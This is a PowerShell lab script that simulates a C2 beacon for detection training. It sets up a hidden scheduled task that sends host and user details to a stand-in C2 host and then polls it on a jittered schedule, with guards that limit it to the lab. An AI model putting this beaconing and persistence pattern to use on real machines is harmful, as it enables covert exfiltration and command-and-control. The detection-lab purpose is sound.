<#
.SYNOPSIS
  L1-05 : Network security monitoring - simulate a scheduled-task HTTP beacon with a known-bad User-Agent
  on WS01, so Suricata, Zeek, PCAP and Sysmon all see the T-1052 scenario.

.DESCRIPTION
  LAB ONLY. Runs on WS01 (corp.internal) as the normal user CORP\m.ahmadi. No admin rights needed.
  -Install :
    1. writes C:\ProgramData\SyncHealth\synchealth.ps1 (a loop of Invoke-WebRequest calls, nothing else)
    2. registers the scheduled task \SyncHealthCheck for the current user, starting in 1 minute,
       action: powershell.exe -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File <script>
    3. the script sends ONE POST /cdn/v2/register (host name, user name, OS build of this lab VM),
       then one GET /cdn/v2/health every 50-70 seconds for -Minutes minutes, then exits by itself.
  -Remove : stops the loop, deletes the task and the folder.

  What this simulates (ATT&CK v20.1): T1053.005 Scheduled Task, T1059.001 PowerShell,
  T1071.001 Web Protocols (C2), T1082/T1033 discovery data in the registration body.
  What it does NOT do: it downloads nothing that runs, executes no server response, hides nothing beyond
  -WindowStyle Hidden, touches no security product. The server (L1-05-lab-http-server.py) only returns text.

  Safety guards: refuses to run outside the corp.internal domain, and refuses if static-cdn-sync.test does
  not resolve into 10.10.99.0/24 (zone from L1-05-Set-LabDnsZone.ps1 on DC01).

  Before: snapshot WS01 (L1-03-pve-snapshots.sh pre). After the chapter: -Remove, then rollback anyway.

.EXAMPLE
  # WS01, normal PowerShell window as m.ahmadi
  Set-ExecutionPolicy -Scope Process Bypass
  .\L1-05-Invoke-UaSimulation.ps1 -Install -Minutes 90
  Get-ScheduledTask -TaskName SyncHealthCheck | Select-Object TaskName,State
.EXAMPLE
  .\L1-05-Invoke-UaSimulation.ps1 -Remove
.NOTES
  Windows PowerShell 5.1 on Windows 11 24H2. Not executed by the author; test in the lab first.
  Uncertain: that a standard user may register a task in the root folder with LogonType Interactive
  (chapter section 10, uncertain details).
#>
[CmdletBinding(DefaultParameterSetName = 'Install')]
param(
    [Parameter(ParameterSetName = 'Install')][switch]$Install,
    [Parameter(ParameterSetName = 'Install')][ValidateRange(5, 240)][int]$Minutes = 90,
    [Parameter(ParameterSetName = 'Remove')][switch]$Remove
)

$ErrorActionPreference = 'Stop'
$TaskName = 'SyncHealthCheck'
$Dir      = 'C:\ProgramData\SyncHealth'
$Script   = Join-Path $Dir 'synchealth.ps1'
$C2Name   = 'static-cdn-sync.test'

# ---- guard 1: lab domain only -----------------------------------------------------------------------
if ($env:USERDNSDOMAIN -ne 'CORP.INTERNAL') {
    throw "Refusing: USERDNSDOMAIN is '$env:USERDNSDOMAIN', expected CORP.INTERNAL (lab only)."
}

if ($Remove) {
    Get-CimInstance Win32_Process -Filter "Name='powershell.exe'" |
        Where-Object { $_.CommandLine -like '*synchealth.ps1*' } |
        ForEach-Object { Stop-Process -Id $_.ProcessId -Force; "Stopped PID $($_.ProcessId)" }
    if (Get-ScheduledTask -TaskName $TaskName -ErrorAction SilentlyContinue) {
        Unregister-ScheduledTask -TaskName $TaskName -Confirm:$false
        "Removed task \$TaskName"
    }
    if (Test-Path $Dir) { Remove-Item $Dir -Recurse -Force; "Removed $Dir" }
    'Done. Roll WS01 back to its pre snapshot as well (L1-03-pve-snapshots.sh).'
    return
}

# ---- guard 2: the C2 name must point into the attacker segment --------------------------------------
$ip = (Resolve-DnsName -Name $C2Name -Type A -ErrorAction Stop | Where-Object Type -eq 'A' | Select-Object -First 1).IPAddress
if (-not $ip -or $ip -notmatch '^10\.10\.99\.\d{1,3}$') {
    throw "Refusing: $C2Name resolves to '$ip', expected 10.10.99.0/24. Run L1-05-Set-LabDnsZone.ps1 on DC01."
}

# ---- the beacon script (plain HTTP requests, response is read and discarded) -------------------------
$beacon = @'
$ua   = 'Mozilla/5.0 (Windows NT 10.0;Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/96.0.4664.110 Safari/537.36'
$base = 'http://static-cdn-sync.test/cdn/v2'
$end  = (Get-Date).AddMinutes(__MINUTES__)
$body = 'h=' + $env:COMPUTERNAME + ';u=' + $env:USERDOMAIN + '\' + $env:USERNAME + ';b=' + [Environment]::OSVersion.Version.Build
$id   = '0000'
try {
    $r  = Invoke-WebRequest -Uri "$base/register" -Method POST -Body $body -ContentType 'text/plain' -UserAgent $ua -UseBasicParsing -TimeoutSec 10
    $id = ($r.Content | ConvertFrom-Json).id
} catch { }
while ((Get-Date) -lt $end) {
    try { Invoke-WebRequest -Uri "$base/health?id=$($env:COMPUTERNAME)-$id" -UserAgent $ua -UseBasicParsing -TimeoutSec 10 | Out-Null } catch { }
    Start-Sleep -Seconds (Get-Random -Minimum 50 -Maximum 71)
}
'@ -replace '__MINUTES__', $Minutes

New-Item -ItemType Directory -Path $Dir -Force | Out-Null
Set-Content -Path $Script -Value $beacon -Encoding ASCII
Set-Content -Path (Join-Path $Dir 'README-L105-LAB-SIMULATION.txt') -Encoding ASCII -Value @"
L1-05 lab simulation (T-1052). Created $(Get-Date -Format o) by $env:USERDOMAIN\$env:USERNAME.
Remove with: .\L1-05-Invoke-UaSimulation.ps1 -Remove
"@

$action    = New-ScheduledTaskAction -Execute 'powershell.exe' `
             -Argument "-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File `"$Script`""
$trigger   = New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(1)
$principal = New-ScheduledTaskPrincipal -UserId "$env:USERDOMAIN\$env:USERNAME" -LogonType Interactive
$settings  = New-ScheduledTaskSettingsSet -ExecutionTimeLimit (New-TimeSpan -Minutes ($Minutes + 5))
Register-ScheduledTask -TaskName $TaskName -Action $action -Trigger $trigger -Principal $principal `
    -Settings $settings -Description 'Sync health check' | Out-Null

"Installed \$TaskName for $env:USERDOMAIN\$env:USERNAME, starts at $((Get-Date).AddMinutes(1).ToUniversalTime().ToString('u')) UTC, runs $Minutes min."
"C2 name $C2Name -> $ip. Watch: SO Alerts (sid 1130020-1130022), Zeek http, Wazuh rules 101500-101501."
